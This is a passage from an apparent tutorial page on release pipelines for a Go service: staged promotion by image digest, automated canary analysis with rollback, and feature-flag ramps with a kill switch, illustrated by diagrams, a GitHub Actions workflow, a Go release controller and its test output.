  <path class="line" d="M568 58 H594" marker-end="url(#arr-rwrp-1)"/>
  <path class="line" d="M760 86 V158" marker-end="url(#arr-rwrp-1)"/>
  <rect class="box ok" x="20" y="160" width="164" height="56" rx="8"/>
  <text x="102" y="183" text-anchor="middle" class="title">Flag ramp</text>
  <text x="102" y="201" text-anchor="middle" class="small">1 → 10 → 50 → 100%</text>
  <text x="102" y="234" text-anchor="middle" class="small">↩ flag off (seconds)</text>
  <rect class="box ok" x="212" y="160" width="164" height="56" rx="8"/>
  <text x="294" y="183" text-anchor="middle" class="title">100% stable</text>
  <text x="294" y="201" text-anchor="middle" class="small">promoted, same digest</text>
  <text x="294" y="234" text-anchor="middle" class="small">↩ rollout undo</text>
  <rect class="box accent" x="404" y="160" width="164" height="56" rx="8"/>
  <text x="486" y="183" text-anchor="middle" class="title">Canary</text>
  <text x="486" y="201" text-anchor="middle" class="small">1 → 5 → 25 → 50%</text>
  <text x="486" y="234" text-anchor="middle" class="small">↩ weight to 0% (seconds)</text>
  <rect class="box" x="596" y="160" width="164" height="56" rx="8"/>
  <text x="678" y="183" text-anchor="middle" class="title">Staging</text>
  <text x="678" y="201" text-anchor="middle" class="small">same digest, smoke</text>
  <text x="678" y="234" text-anchor="middle" class="small">↩ redeploy previous digest</text>
  <path class="line" d="M212 188 H186" marker-end="url(#arr-rwrp-1)"/>
  <path class="line" d="M404 188 H378" marker-end="url(#arr-rwrp-1)"/>
  <path class="line" d="M596 188 H570" marker-end="url(#arr-rwrp-1)"/>
  <rect class="box muted" x="20" y="262" width="740" height="56" rx="8"/>
  <text x="390" y="285" text-anchor="middle" class="title">Metrics + SLOs: they drive the Canary and Flag ramp decisions</text>
  <text x="390" y="303" text-anchor="middle" class="small">error rate and p99 of each arm, compared with the stable arm at the same time → automated promote / rollback</text>
</svg>
<figcaption>Read it as a snake: top row left to right (build), bottom row right to left (release). The small line under each stage is its rollback lever. Levers get faster further down the pipe: a flag flips in seconds, a revert on main takes a full CI run.</figcaption>
</figure>

<h3>The stages, in order</h3>
<ol>
  <li><strong>Trunk commit.</strong> Small PRs merged into <code>main</code> at least daily, unfinished work hidden behind a flag instead of a long-lived branch (<a href="#ci-cd">CI/CD</a>).</li>
  <li><strong>CI with caches.</strong> <code>go vet</code>, <code>go test -race</code>, lint, <code>govulncheck</code>. Module and build caches keyed on <code>go.sum</code> keep it in minutes; a slow pipeline makes people batch changes, and big batches are risky (<a href="#build-caching">Build Caching</a>, <a href="#dependency-hell">Dependency Hell</a>).</li>
  <li><strong>Version tag.</strong> A SemVer tag such as <code>v1.8.2</code>, ideally cut by release-please or semantic-release from Conventional Commits. A tag is never moved: a fix is <code>v1.8.3</code> (<a href="#semantic-versioning">Semantic Versioning</a>).</li>
  <li><strong>Image, built once.</strong> The tag builds one image. Every later stage refers to its digest (<code>@sha256:…</code>), so staging and production run the exact same bytes (<a href="#docker">Docker</a>).</li>
  <li><strong>Staging.</strong> Same digest, production-like config, a smoke test that checks <code>/version</code>, not just <code>/healthz</code> (<a href="#real-world-infrastructure-stack">Real-World Infrastructure Stack</a>).</li>
  <li><strong>Canary.</strong> A slice of production traffic goes to the new version; error rate and latency are compared with the stable version <em>at the same time</em>; a failed check sets the weight to 0 automatically (<a href="#canary-releases">Canary Releases</a>, <a href="#slos">SLOs</a>).</li>
  <li><strong>100%.</strong> The new pods replace the old ones by a <a href="#rolling-deployments">rolling update</a> with readiness probes (or a <a href="#blue-green-deployment">blue-green</a> switch). Old ReplicaSets and old image digests are kept, so going back is one command.</li>
  <li><strong>Feature flag ramp.</strong> The code was deployed dark. Now the flag turns the feature on for 1%, 10%, 50%, 100% of users, with a kill switch. Deploy and release are separate events (<a href="#feature-flags">Feature Flags</a>).</li>
</ol>
<p>Two rules tie it together. <strong>Change one thing at a time</strong>: a canary and a flag ramp never overlap, so a metric change points at exactly one cause. And <strong>every forward step has a tested way back</strong>, chosen so the fastest lever is tried first (<a href="#rollbacks">Rollbacks</a>).</p>

<h3>Which technique answers which risk</h3>
<table>
  <tr><th>Risk</th><th>Caught by</th><th>Where</th><th>Way back</th><th>How fast</th></tr>
  <tr><td>Logic bug, data race</td><td>Unit tests, <code>-race</code>, review</td><td>CI, before merge</td><td>Don't merge; <code>git revert</code></td><td>Minutes</td></tr>
  <tr><td>Slow feedback leads to big, risky batches</td><td>Build and test caching</td><td>CI</td><td>n/a (it's a speed fix)</td><td>n/a</td></tr>
  <tr><td>Vulnerable or conflicting dependency</td><td><code>go.sum</code>, <code>govulncheck</code>, Dependabot/Renovate PRs</td><td>CI</td><td>Pin the previous version, cut a patch</td><td>A release cycle</td></tr>
  <tr><td>Breaking change for API or library users</td><td>SemVer rules, <code>apidiff</code>/<code>gorelease</code></td><td>Before tagging</td><td>Major bump, keep the old version (<a href="#api-versioning">API Versioning</a>)</td><td>n/a</td></tr>
  <tr><td>"Works on CI, fails when deployed"</td><td>Staging with the same digest, smoke test</td><td>Staging</td><td>Redeploy the previous digest</td><td>Minutes</td></tr>
  <tr><td>Fails only under real traffic and data</td><td>Canary analysis vs the stable arm</td><td>Production, 1–50%</td><td>Canary weight to 0</td><td>Seconds</td></tr>
  <tr><td>Capacity dip or cold pods during the swap</td><td>Rolling update with readiness probes, or blue-green</td><td>Production</td><td><code>kubectl rollout undo</code>, switch back</td><td>Seconds to minutes</td></tr>
  <tr><td>Feature bug for some users</td><td>Flag ramp with an error budget</td><td>Production, per user</td><td>Flag off</td><td>Seconds</td></tr>
  <tr><td>New version writes data the old one can't read</td><td>Expand/contract migrations, tolerant readers</td><td>Database</td><td>Usually none: roll forward (<a href="#database-migrations">Database Migrations</a>)</td><td>n/a</td></tr>
</table>

<div class="callout warn"><strong>A rollback moves code, not data.</strong> Setting the canary weight to 0 or undoing a rollout puts the old binary back in seconds. It does not undo a dropped column, rows written in a new format, emails already sent or a payment already captured. Design every release so that the previous version can still run against whatever the new version wrote, or accept that this step can only be fixed forward.</div>

<h3>An incident, walked through</h3>
<p>A <strong>hypothetical</strong> morning, using exactly the numbers the Example below produces. A Renovate PR bumps a JSON library by a patch version. All tests pass. In production the new version fails 1 request in 25 on a payload shape the tests never had.</p>
<figure class="diagram">
<svg viewBox="0 0 780 260" role="img" aria-label="Hypothetical incident timeline: v1.8.1 passes CI and staging, canary 1 percent sees too few requests, canary 5 percent fails and weight goes to zero, v1.8.2 is promoted, the flag at 10 percent blows the error budget and the kill switch turns it off.">
  <defs><marker id="arr-rwrp-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <path class="line" d="M20 130 H760" marker-end="url(#arr-rwrp-2)"/>
  <rect class="box ok" x="15" y="22" width="170" height="72" rx="8"/>
  <text x="100" y="44" text-anchor="middle" class="title">09:00 v1.8.1 tag</text>
  <text x="100" y="63" text-anchor="middle" class="small">dependency bump, CI green</text>
  <text x="100" y="80" text-anchor="middle" class="small">staging smoke passes</text>
  <path class="line ok" d="M100 94 V130"/>
  <circle class="box ok" cx="100" cy="130" r="4"/>
  <rect class="box" x="140" y="166" width="170" height="72" rx="8"/>
  <text x="225" y="188" text-anchor="middle" class="title">09:20 canary 1%</text>
  <text x="225" y="207" text-anchor="middle" class="small">20 requests, 0 errors</text>
  <text x="225" y="224" text-anchor="middle" class="small">too few to judge → next</text>
  <path class="line" d="M225 130 V166"/>
  <circle class="box" cx="225" cy="130" r="4"/>
  <rect class="box bad" x="265" y="22" width="170" height="72" rx="8"/>
  <text x="350" y="44" text-anchor="middle" class="title">09:30 canary 5%</text>
  <text x="350" y="63" text-anchor="middle" class="small">4.35% vs 0.10% stable</text>
  <text x="350" y="80" text-anchor="middle" class="small">FAIL → weight 0%</text>
  <path class="line bad" d="M350 94 V130"/>
  <circle class="box bad" cx="350" cy="130" r="4"/>
  <rect class="box ok" x="390" y="166" width="170" height="72" rx="8"/>
  <text x="475" y="188" text-anchor="middle" class="title">10:15 v1.8.2</text>
  <text x="475" y="207" text-anchor="middle" class="small">bump reverted; 1→50% clean</text>
  <text x="475" y="224" text-anchor="middle" class="small">promoted to 100%</text>
  <path class="line ok" d="M475 130 V166"/>
  <circle class="box ok" cx="475" cy="130" r="4"/>
  <rect class="box bad" x="515" y="22" width="170" height="72" rx="8"/>
  <text x="600" y="44" text-anchor="middle" class="title">11:40 flag at 10%</text>
  <text x="600" y="63" text-anchor="middle" class="small">2.25% > 1% error budget</text>
  <text x="600" y="80" text-anchor="middle" class="small">kill switch → flag 0%</text>
  <path class="line bad" d="M600 94 V130"/>
  <circle class="box bad" cx="600" cy="130" r="4"/>
  <rect class="box ok" x="604" y="166" width="170" height="72" rx="8"/>
  <text x="689" y="188" text-anchor="middle" class="title">11:41 0.10% errors</text>
  <text x="689" y="207" text-anchor="middle" class="small">no deploy, no rebuild</text>
  <text x="689" y="224" text-anchor="middle" class="small">postmortem, then re-ramp</text>
  <path class="line ok" d="M690 130 V166"/>
  <circle class="box ok" cx="690" cy="130" r="4"/>
</svg>
<figcaption>Hypothetical timeline. The 1% step passed only because 20 requests carry almost no information; the 5% step had about 100 requests and four errors, enough to fail. The second bug was in a feature that shipped dark, so the fix was a flag flip, not a deploy.</figcaption>
</figure>
<p>What each gate did, and did not do:</p>
<ul>
  <li><strong>CI and staging passed.</strong> They were never going to catch a bug that needs real payloads. That is not a failure of CI; it is why the canary exists.</li>
  <li><strong>The canary limited the damage.</strong> At 5%, about 4.35% of 5% of requests failed: roughly 0.2% of all traffic, for one analysis window. With a plain rolling update, every user would have seen the 4% error rate within minutes.</li>
  <li><strong>The rollback needed no human.</strong> The analysis set the weight to 0. On-call got a ticket, not a 3 a.m. page.</li>
  <li><strong>The flag was the fastest lever.</strong> The checkout bug lived in code that was already at 100% of pods. Rolling back the deploy would have been slower and would also have removed the dependency fix. Turning the flag off took one write.</li>
</ul>

<h3>Defaults to start with</h3>
<p>Starting points for a typical HTTP service, not standards. Tune them to your traffic and your <a href="#error-budgets">error budget</a>.</p>
<table>
  <tr><th>Stage</th><th>Start with</th><th>Why</th></tr>
  <tr><td>Trunk</td><td>PRs merged within a day; flags instead of long-lived branches</td><td>Small diffs are easy to review and easy to revert</td></tr>
  <tr><td>CI</td><td>Under 10 minutes; caches keyed on <code>go.sum</code> + Go version + OS</td><td>Fast feedback keeps batches small</td></tr>
  <tr><td>Versioning</td><td>SemVer tags from Conventional Commits; tags are immutable</td><td>Readers of the version know what changed</td></tr>
  <tr><td>Image</td><td>Tag with version and git SHA, deploy by digest, keep old digests</td><td>The rollback target must still exist</td></tr>
  <tr><td>Staging</td><td>Same digest, smoke test checks <code>/version</code> and one real path</td><td>Proves the deploy, not just the build</td></tr>
  <tr><td>Rolling</td><td>Kubernetes defaults (<code>maxSurge</code> and <code>maxUnavailable</code> 25%) plus a readiness probe; <code>maxUnavailable: 0</code> for few replicas</td><td>No traffic to pods that aren't ready</td></tr>
  <tr><td>Canary</td><td>1 → 5 → 25 → 50 → 100%; each step a minimum time <em>and</em> a minimum number of requests</td><td>Small steps limit the blast radius; minimums give the analysis enough data</td></tr>
  <tr><td>Analysis</td><td>Error rate ≤ stable + 1 point; p99 ≤ stable × 1.2; ignore fewer than 3 errors</td><td>Compare with the concurrent stable arm, not last week</td></tr>
  <tr><td>Flags</td><td>Default off; ramp 1 → 10 → 50 → 100%; an owner and a removal date</td><td>Release is reversible; flag debt stays visible</td></tr>
  <tr><td>Rollback</td><td>Automatic on failed analysis; rehearsed on staging every month</td><td>An untested rollback is a hope, not a plan</td></tr>
</table>

<h2>Example</h2>
<p>Two parts: the workflow that turns a version tag into a deployed digest, and a small release controller that does what Argo Rollouts or Flagger do in a real cluster: step the canary, compare it with the stable version, roll back on its own, then ramp a flag with a kill switch.</p>

<h3>1. The release workflow</h3>
<p>Pushing a version tag starts the release; normal commits on <code>main</code> run the CI workflow from the <a href="#ci-cd">CI/CD</a> page. The image is built once and every later job uses its <em>digest</em>, passed through job outputs. Registry access uses the short-lived <code>GITHUB_TOKEN</code>; cloud access uses OIDC (<code>id-token: write</code>) instead of stored keys (<a href="#secrets-management">Secrets Management</a>). The <code>production</code> environment carries the required-reviewer gate, and <code>concurrency</code> stops two releases from racing:</p>
<pre><code>name: release
on:
  push:
    tags: ["v*.*.*"] # main already ran ci.yml; a version tag starts a release

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-go@v7
        with:
          go-version-file: go.mod
          cache-dependency-path: go.sum # restores GOMODCACHE + GOCACHE
      - run: go vet ./...
      - run: go test -race ./...

  image:
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write # push to ghcr.io with the short-lived GITHUB_TOKEN
    outputs:
      digest: &#36;{{ steps.build.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: &#36;{{ github.actor }}
          password: &#36;{{ secrets.GITHUB_TOKEN }}
      - id: build
        uses: docker/build-push-action@v7
        with:
          push: true
          tags: |
            ghcr.io/&#36;{{ github.repository }}:&#36;{{ github.ref_name }}
            ghcr.io/&#36;{{ github.repository }}:&#36;{{ github.sha }}
          build-args: VERSION=&#36;{{ github.ref_name }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

  staging:
    needs: image
    runs-on: ubuntu-latest
    environment: staging
    permissions:
      contents: read
      id-token: write # OIDC to the cloud: no long-lived keys in secrets
    env:
      IMAGE: ghcr.io/&#36;{{ github.repository }}@&#36;{{ needs.image.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - run: ./deploy/apply.sh staging "$IMAGE"
      - run: ./deploy/smoke.sh staging "$GITHUB_REF_NAME"

  production:
    needs: [image, staging]
    runs-on: ubuntu-latest
    environment: production # required reviewers gate this job
    concurrency:
      group: production
      cancel-in-progress: false # never kill a half-done canary
    permissions:
      contents: read
      id-token: write
    env:
      IMAGE: ghcr.io/&#36;{{ github.repository }}@&#36;{{ needs.image.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      # Starts the canary; analysis and rollback run in the cluster
      # (Argo Rollouts / Flagger), not in this job.
      - run: ./deploy/apply.sh production "$IMAGE"</code></pre>
<pre><code>$ go run github.com/rhysd/actionlint/cmd/actionlint@v1.7.12 -no-color .github/workflows/release.yml
$ echo $?
0
$ go vet ./... &amp;&amp; go test -race -count=1 ./...     # the test job, run locally
ok  	example.com/rwrp	3.764s</code></pre>
<p>actionlint found nothing (shellcheck was not installed, so the <code>run:</code> scripts were not checked). The <code>deploy/*.sh</code> scripts are placeholders; this workflow was linted, never run on GitHub.</p>

<h3>2. A release controller</h3>
<p>Two versions run as real local HTTP servers (<code>httptest</code>). Each version plants its failures deterministically, every n-th request, so the run is reproducible. Users are assigned to the canary by hashing their id, so the same user stays on the same version (sticky), and flags use the same hashing:</p>
<pre><code>// bucket maps key to 0..9999. Same key, same bucket: users stay sticky.
func bucket(key string) int {
	h := fnv.New32a()
	h.Write([]byte(key))
	return int(h.Sum32() % 10000)
}

// Flags (name -&gt; % of users) and Service (one version, with planted
// failures) are left out here; Flags.Enabled uses bucket(flag+":"+user).

// Arm is one side of the traffic split: a version and its URL.
type Arm struct{ Version, URL string }

type stats struct{ req, err int }

func (s stats) rate() float64 {
	if s.req == 0 {
		return 0
	}
	return 100 * float64(s.err) / float64(s.req)
}

// Controller drives a release: canary steps with automated analysis,
// then feature-flag ramps with an automatic kill switch.
type Controller struct {
	Stable, Canary Arm
	Weight         int // % of users routed to Canary
	Flags          *Flags
	Steps          []int   // canary weights before promotion, e.g. 1, 5, 25, 50
	Window         int     // requests per analysis window
	MinErrors      int     // fewer canary errors than this is treated as noise
	MaxExtraPct    float64 // canary may exceed the stable error rate by this much
	MaxErrorPct    float64 // overall error budget for a flag ramp
	Log            io.Writer
	user           int
}

// traffic sends one window of real HTTP requests through the split.
func (c *Controller) traffic() (stable, canary stats) {
	for range c.Window {
		c.user++
		u := fmt.Sprintf("user-%d", c.user%5000)
		arm, st := c.Stable, &amp;stable
		if bucket("canary:"+u) &lt; c.Weight*100 {
			arm, st = c.Canary, &amp;canary
		}
		st.req++
		resp, err := http.Get(arm.URL + "/?user=" + u)
		if err != nil || resp.StatusCode &gt;= 500 {
			st.err++
		}
		if resp != nil {
			resp.Body.Close()
		}
	}
	return stable, canary
}

// RunCanary steps the canary weight and returns true if it was promoted.
func (c *Controller) RunCanary(canary Arm) bool {
	c.Canary = canary
	for _, w := range c.Steps {
		c.Weight = w
		s, k := c.traffic()
		limit := s.rate() + c.MaxExtraPct
		fmt.Fprintf(c.Log, "  step %2d%%: stable %4d req %d err | canary %4d req %2d err %5.2f%%",
			w, s.req, s.err, k.req, k.err, k.rate())
		if k.err &gt;= c.MinErrors &amp;&amp; k.rate() &gt; limit {
			fmt.Fprintf(c.Log, " &gt; limit %.2f%% -&gt; FAIL&#92;n", limit)
			c.Weight = 0 // the rollback: one assignment, nothing rebuilt
			fmt.Fprintf(c.Log, "  rollback: weight 0%%, all traffic on %s&#92;n", c.Stable.Version)
			return false
		}
		fmt.Fprintln(c.Log, " -&gt; ok")
	}
	c.Stable, c.Weight = canary, 0
	fmt.Fprintf(c.Log, "  promoted: 100%% on %s&#92;n", canary.Version)
	return true
}

// Ramp turns a flag up and kills it if the error budget is blown.
func (c *Controller) Ramp(flag string, pct int) bool {
	c.Flags.Set(flag, pct)
	s, _ := c.traffic()
	fmt.Fprintf(c.Log, "  %s at %d%%: %d req %d err %.2f%%", flag, pct, s.req, s.err, s.rate())
	if s.rate() &lt;= c.MaxErrorPct {
		fmt.Fprintln(c.Log, " -&gt; ok")
		return true
	}
	fmt.Fprintf(c.Log, " &gt; %.2f%% -&gt; KILL SWITCH&#92;n", c.MaxErrorPct)
	c.Flags.Set(flag, 0) // no deploy, no rebuild
	s, _ = c.traffic()
	fmt.Fprintf(c.Log, "  %s at 0%%: %d req %d err %.2f%%&#92;n", flag, s.req, s.err, s.rate())
	return false
}</code></pre>
<p>The scenario from the timeline: <code>v1.8.0</code> is stable with a 0.1% background error rate; <code>v1.8.1</code> fails 4% (the dependency bump); <code>v1.8.2</code> is clean but carries a dark-launched checkout path that fails 1 call in 5 for flagged users. Each window is 2,000 requests, standing in for a few minutes of traffic:</p>
<pre><code>package release

import (
	"fmt"
	"net/http/httptest"
	"os"
)

func serve(s *Service) Arm {
	return Arm{Version: s.Version, URL: httptest.NewServer(s).URL}
}

func Example() {
	flags := &amp;Flags{}
	c := &amp;Controller{
		Stable:      serve(&amp;Service{Version: "v1.8.0", FailEvery: 1000, Flags: flags}),
		Flags:       flags,
		Steps:       []int{1, 5, 25, 50},
		Window:      2000,
		MinErrors:   3,
		MaxExtraPct: 1.0,
		MaxErrorPct: 1.0,
		Log:         os.Stdout,
	}

	// A dependency bump that passed CI but fails 4% of real requests.
	fmt.Println("canary v1.8.1 (dependency bump)")
	c.RunCanary(serve(&amp;Service{Version: "v1.8.1", FailEvery: 25, Flags: flags}))

	// The fixed build. The new checkout ships dark: its flag is at 0%.
	fmt.Println("canary v1.8.2 (bump reverted)")
	c.RunCanary(serve(&amp;Service{Version: "v1.8.2", FailEvery: 1000, BuggyFeature: true, Flags: flags}))

	fmt.Println("release new-checkout")
	c.Ramp("new-checkout", 1)
	c.Ramp("new-checkout", 10)
}</code></pre>
<pre><code>$ go test -run Example -v .
canary v1.8.1 (dependency bump)
  step  1%: stable 1980 req 1 err | canary   20 req  0 err  0.00% -&gt; ok
  step  5%: stable 1908 req 2 err | canary   92 req  4 err  4.35% &gt; limit 1.10% -&gt; FAIL
  rollback: weight 0%, all traffic on v1.8.0
canary v1.8.2 (bump reverted)
  step  1%: stable 1988 req 2 err | canary   12 req  0 err  0.00% -&gt; ok
  step  5%: stable 1898 req 2 err | canary  102 req  0 err  0.00% -&gt; ok
  step 25%: stable 1511 req 2 err | canary  489 req  0 err  0.00% -&gt; ok
  step 50%: stable  992 req 1 err | canary 1008 req  1 err  0.10% -&gt; ok
  promoted: 100% on v1.8.2
release new-checkout
  new-checkout at 1%: 2000 req 4 err 0.20% -&gt; ok
  new-checkout at 10%: 2000 req 45 err 2.25% &gt; 1.00% -&gt; KILL SWITCH
  new-checkout at 0%: 2000 req 2 err 0.10%
PASS</code></pre>
<p>Read the output step by step:</p>
<ul>
  <li><strong>1% step:</strong> 20 canary requests and 0 errors. At a 4% error rate you'd expect 0.8 errors here, so "0 errors" says almost nothing. <code>MinErrors: 3</code> makes the controller treat it as noise and move on, which is safe only because the next step is still small.</li>
  <li><strong>5% step:</strong> 92 requests, 4 errors, 4.35% against a limit of 1.10% (stable 0.10% + 1 point). Fail, weight 0, all users back on <code>v1.8.0</code>. Nothing was rebuilt.</li>
  <li><strong><code>v1.8.2</code></strong> passes 1–50% (one background error at 50% is within the limit) and is promoted.</li>
  <li><strong>Flag ramp:</strong> 1% is fine (0.20%); 10% pushes the overall rate to 2.25%, above the 1% budget. The kill switch sets the flag to 0 and the next window is back to 0.10%.</li>
</ul>
<p>The controller ramps the flag only after <code>RunCanary</code> returns: canary and flag never change at once. In a real cluster, the analysis would query Prometheus (or similar) for each arm instead of counting responses itself, and a failed analysis in Argo Rollouts likewise aborts the rollout and sets the canary weight back to zero.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>A pipeline that deploys but can't roll back.</strong> The previous image was garbage-collected, the migration dropped a column, or nobody has ever run the rollback. Keep old digests, use expand/contract migrations, and rehearse the rollback on staging (<a href="#rollbacks">Rollbacks</a>).</li>
  <li><strong>Flags and canaries changing at once.</strong> Errors rise during a canary that also flipped a flag: which one do you undo? Freeze flag changes while a canary runs, and ship config and code changes separately.</li>
  <li><strong>Skipping staging under pressure.</strong> The hotfix that skips the gates is the change most likely to need them. Make the normal path fast enough that nobody wants a shortcut; if you need an emergency path, make it the same pipeline with shorter canary steps, not a different one.</li>
  <li><strong>Promoting by rebuilding.</strong> A per-environment build resolves dependencies and base images again, so production runs bytes nobody tested. Build once, promote the digest.</li>
  <li><strong>An analysis that can't fail.</strong> Loose thresholds, too few requests (the 1% step above), or a canary that never hits the risky code path. Set a minimum sample per step, and check that the canary actually serves the endpoints that changed.</li>
  <li><strong>Comparing with last week.</strong> Traffic mix, time of day and upstream health all change. Compare the canary with the stable arm over the same window (<a href="#metrics">Metrics</a>, <a href="#alerts">Alerts</a>).</li>
  <li><strong>Automating the deploy, not the decision.</strong> If promotion and rollback wait for a human to watch a dashboard, the pipeline is only as fast as the slowest on-call reply. Automate rollback on failed analysis; keep humans for promotion to production if you must.</li>
</ul>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>Each stage answers one risk: CI proves the code, staging proves the deploy, the canary proves real traffic, the flag controls who sees the feature.</li>
  <li>Build once, tag with SemVer, promote one digest; never re-tag and never rebuild per environment.</li>
  <li>Every step forward has an automated, rehearsed way back, and the fastest lever (flag off, weight 0) comes first. Data changes need expand/contract, because they can't be rolled back.</li>
  <li>Change one thing at a time, and judge each step against the stable version over the same window with enough requests to mean something.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#ci-cd">CI/CD</a> · <a href="#canary-releases">Canary Releases</a> · <a href="#feature-flags">Feature Flags</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#real-world-infrastructure-stack">Real-World Infrastructure Stack</a> · <a href="#error-budgets">Error Budgets</a></p>
`;
